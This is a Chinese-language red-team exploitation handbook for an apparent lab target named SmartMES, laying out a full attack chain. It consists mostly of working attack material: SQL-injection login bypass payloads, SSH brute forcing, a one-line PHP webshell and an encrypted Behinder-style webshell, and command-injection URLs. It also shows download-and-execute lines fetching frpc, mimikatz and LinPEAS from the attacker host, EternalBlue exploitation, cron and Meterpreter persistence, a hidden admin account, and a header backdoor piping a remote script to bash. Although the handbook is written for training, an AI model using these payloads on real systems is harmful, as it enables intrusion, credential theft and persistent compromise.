# SmartMES 红队利用手册

> 本手册面向红队渗透测试人员，包含完整的攻击链操作指引。

## 准备工作

### 攻击机环境

- Kali Linux（安装以下工具）
  - Hydra（弱口令爆破）
  - BurpSuite（Web渗透）
  - frp（内网穿透）
  - Bettercap（ARP欺骗/流量劫持）
  - 蚁剑/冰蝎/哥斯拉（Webshell管理）
  - mimikatz（凭据提取）
  - PowerSploit（PowerShell渗透框架）
  - Empire / Covenant（C2框架）
- 靶场地址：`http://靶机IP`（Docker环境为 `http://localhost`）

### 网络拓扑

```
外网攻击机 → DMZ区(Web 192.168.10.10 + DNS/邮件 192.168.10.20) → 办公区(运维PC 192.168.20.10) → 核心区(DB 192.168.30.10)
```

---

## 阶段一：信息收集

### 1.1 端口扫描

```bash
nmap -sC -sV -p- 靶机IP
```

预期开放端口：22 (SSH)、80 (HTTP)

### 1.2 目录枚举

```bash
gobuster dir -u http://靶机IP -w /usr/share/wordlists/dirb/common.txt -x php
dirb http://靶机IP /usr/share/wordlists/dirb/common.txt
```

重点关注：`/admin/`、`/install.php`、`/diagnostic.php`、`/uploads/`

### 1.3 敏感信息泄露 (V-05)

```
http://靶机IP/?debug=1
http://靶机IP/login.php?debug=1
```

输出数据库主机、用户名、密码等配置信息。

---

## 阶段二：边界突破

### 2.1 SQL注入 - 万能密码绕过 (V-01)

**目标**：`http://靶机IP/login.php`

**Payload**：
```
用户名: admin' OR '1'='1' --
密码:   (任意)
```

> 注意：`--` 后面必须有一个空格

**其他Payload**：
```
用户名: admin' -- 
密码:   (任意)
```
```
用户名: ' OR 1=1 -- 
密码:   (任意)
```

**BurpSuite操作**：
```
POST /login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin%27+OR+%271%27%3D%271%27+--+&password=test
```

成功后以管理员身份进入后台。

### 2.2 SSH弱口令爆破 (V-09)

**前提**：靶场开启SSH服务（端口22），root密码为弱口令。

```bash
# Hydra SSH爆破
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://靶机IP

# 快速测试（已知弱口令）
ssh root@靶机IP
# 密码: root 或 123456 或 password
```

### 2.3 Webshell上传 (V-03)

**目标**：`http://靶机IP/upload.php`

**步骤**：

1. 创建一句话木马 `shell.php`：
```php
<?php @eval($_POST['cmd']); ?>
```

或使用更隐蔽的冰蝎/哥斯拉马：
```php
<?php
@error_reporting(0);
session_start();
$key="e45e329feb5d925b";
$_SESSION['k']=$key;
session_write_close();
$post=file_get_contents("php://input");
if(!extension_loaded('openssl')){
    $t="base64_"."decode";
    $post=$t($post."");
    for($i=0;$i<strlen($post);$i++){
        $post[$i] = $post[$i]^$key[$i+1&15];
    }
}else{
    $post=openssl_decrypt($post,"AES128",$key);
}
$arr=explode('|',$post);
$func=$arr[0];
$params=$arr[1];
class C{public function __invoke($p){eval($p."");}}
@call_user_func(new C(),$params);
?>
```

2. 登录后台 → 文件上传 → 选择 `shell.php` → 上传

3. 确认上传成功，访问 `http://靶机IP/uploads/shell.php`

4. 使用蚁剑/冰蝎连接：
   - URL: `http://靶机IP/uploads/shell.php`
   - 密码: `cmd`

### 2.4 命令注入 + 内网穿透 (V-04)

**目标**：`http://靶机IP/diagnostic.php`

**Payload**：
```
http://靶机IP/diagnostic.php?ip=127.0.0.1; whoami
http://靶机IP/diagnostic.php?ip=127.0.0.1; id
http://靶机IP/diagnostic.php?ip=127.0.0.1; cat /etc/passwd
http://靶机IP/diagnostic.php?ip=127.0.0.1; uname -a
```

**信息收集**：
```bash
# 探测内网
http://靶机IP/diagnostic.php?ip=192.168.10.1   # 网关
http://靶机IP/diagnostic.php?ip=192.168.30.10   # 数据库服务器
http://靶机IP/diagnostic.php?ip=192.168.10.20   # DNS/邮件服务器
```

**frp内网穿透**：

1. 攻击机配置 `frps.ini`：
```ini
[common]
bind_port = 7000
```

2. 启动frp服务端：
```bash
./frps -c frps.ini
```

3. 攻击机启动HTTP服务托管frpc文件：
```bash
python3 -m http.server 8000
```

4. 通过命令注入下载并执行frpc：
```
http://靶机IP/diagnostic.php?ip=127.0.0.1; curl -o /tmp/frpc http://攻击机IP:8000/frpc
http://靶机IP/diagnostic.php?ip=127.0.0.1; chmod +x /tmp/frpc
```

5. 创建frpc配置并执行：
```
http://靶机IP/diagnostic.php?ip=127.0.0.1; echo '[common]
server_addr = 攻击机IP
server_port = 7000

[socks5]
type = tcp
remote_port = 1080
plugin = socks5' > /tmp/frpc.ini

http://靶机IP/diagnostic.php?ip=127.0.0.1; /tmp/frpc -c /tmp/frpc.ini &
```

6. 配置攻击机代理（如proxychains），通过 socks5://127.0.0.1:1080 访问内网。

### 2.5 ARP欺骗劫持DMZ区流量

**前提**：DMZ区Web服务器(192.168.10.10)与DNS/邮件服务器(192.168.10.20)在同一网段。

**步骤**：

1. 上传Bettercap到Web服务器（通过Webshell或命令注入）：
```bash
# 在攻击机上编译或下载静态版本
wget https://github.com/bettercap/bettercap/releases/...

# 通过命令注入上传
curl -o /tmp/bettercap http://攻击机IP:8000/bettercap
chmod +x /tmp/bettercap
```

2. 执行ARP欺骗：
```bash
# 扫描内网
/tmp/bettercap -eval "net.probe on; sleep 3; net.show; q"

# 欺骗所有DMZ主机
/tmp/bettercap -eval "set arp.spoof.targets 192.168.10.20; arp.spoof on; net.sniff on"
```

3. 捕获DNS请求、SMTP认证凭据等流量。

---

## 阶段三：内网横向移动

### 3.1 mimikatz提取凭据 (Web服务器)

**前提**：Web服务器为Windows IIS + PHP，或渗透后已获得高权限。

```powershell
# 上传mimikatz
certutil -urlcache -f http://攻击机IP:8000/mimikatz.exe C:\Windows\Temp\m.exe

# 提取凭据
C:\Windows\Temp\m.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

> 若Web服务器为Linux，改用 LinPEAS 枚举敏感信息：
```bash
curl http://攻击机IP:8000/linpeas.sh | bash
grep -r "password" /var/www/html/project/public/config.php
```

### 3.2 攻击办公区运维主机

**目标**：192.168.20.10 (Windows 10)

常见攻击路径：
- **MS17-010 (EternalBlue)** SMB漏洞
- **MS08-067** 旧版Windows
- **BlueKeep (CVE-2019-0708)** RDP漏洞
- **PrintNightmare (CVE-2021-34527)** 打印服务

```bash
# Metasploit扫描
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.20.10
run

# 若存在漏洞，执行利用
use exploit/windows/smb/ms17_010_eternalblue
set RHOST 192.168.20.10
set LHOST 攻击机IP
exploit
```

### 3.3 PowerSploit无文件注入

```powershell
# 通过已获得的Web服务器跳板执行
powershell -NoP -NonI -Exec Bypass -C "IEX(New-Object Net.WebClient).DownloadString('http://攻击机IP:8000/Invoke-Mimikatz.ps1')"
```

### 3.4 LLMNR/NBT-NS投毒

```bash
# Responder监听
responder -I eth0 -wrf

# 等待办公区内主机发起NetBIOS名称解析请求，捕获NTLMv2哈希
```

### 3.5 端口映射访问核心数据库

从运维PC建立代理跳板到核心区：

```bash
# SSH动态转发（若运维PC有SSH客户端）
ssh -D 1081 user@192.168.30.10

# 或使用Meterpreter的portfwd
portfwd add -l 3306 -p 3306 -r 192.168.30.10
```

---

## 阶段四：权限提升与持久化

### 4.1 本地提权

**Linux提权**：
```bash
# 查找SUID文件
find / -perm -4000 -type f 2>/dev/null

# 查看sudo权限
sudo -l

# 内核漏洞检查
uname -a
searchsploit linux kernel 4.x
```

**Windows提权**：
```powershell
# 检查系统补丁
systeminfo
wmic qfe list

# 提权枚举
PowerUp.ps1
```

### 4.2 Meterpreter持久化

```bash
# Metasploit
run persistence -X -i 30 -p 4444 -r 攻击机IP
run scheduleme -m 1 -e /tmp/backdoor.sh

# 或者使用Cron
echo "*/5 * * * * /tmp/backdoor.sh" | crontab -
```

### 4.3 隐藏特权账号

```sql
-- 在MySQL中创建隐藏管理员
INSERT INTO users (username, password, email, role)
VALUES ('sys_maint', 'SysM@int2026!', 'sys@localhost', 'admin');
```

### 4.4 V-08 后门利用

```bash
# HTTP头后门 — 无需登录，直接执行系统命令
curl -H "X-Backdoor-Auth: secret" -H "X-Cmd: id" http://靶机IP/index.php
curl -H "X-Backdoor-Auth: secret" -H "X-Cmd: cat /etc/passwd" http://靶机IP/index.php
curl -H "X-Backdoor-Auth: secret" -H "X-Cmd: curl http://攻击机IP/shell.sh | bash" http://靶机IP/index.php
```

### 4.5 DNS隧道建立隐蔽通信

```bash
# dnscat2
# 服务端（攻击机）
ruby ./dnscat2.rb

# 客户端（靶机）
./dnscat 攻击机域名
```

---

## 完整攻击链总结

```
信息收集 → SQL注入登录 → 文件上传Webshell → 命令注入/frp内网穿透
    → ARP欺骗DMZ流量 → 凭据提取横向移动 → 攻击办公主机
    → 端口映射访问DB → 提权持久化 → 隐蔽通道维持
```

## 工具资源

| 工具 | 用途 | 获取方式 |
|------|------|----------|
| Hydra | SSH/HTTP爆破 | `apt install hydra` |
| BurpSuite | Web渗透 | https://portswigger.net |
| 蚁剑 | Webshell管理 | https://github.com/AntSwordProject |
| frp | 内网穿透 | https://github.com/fatedier/frp |
| Bettercap | ARP欺骗 | `apt install bettercap` |
| mimikatz | 凭据提取 | https://github.com/gentilkiwi/mimikatz |
| PowerSploit | PowerShell渗透 | https://github.com/PowerShellMafia/PowerSploit |
| LinPEAS | Linux枚举 | https://github.com/carlospolop/PEASS-ng |
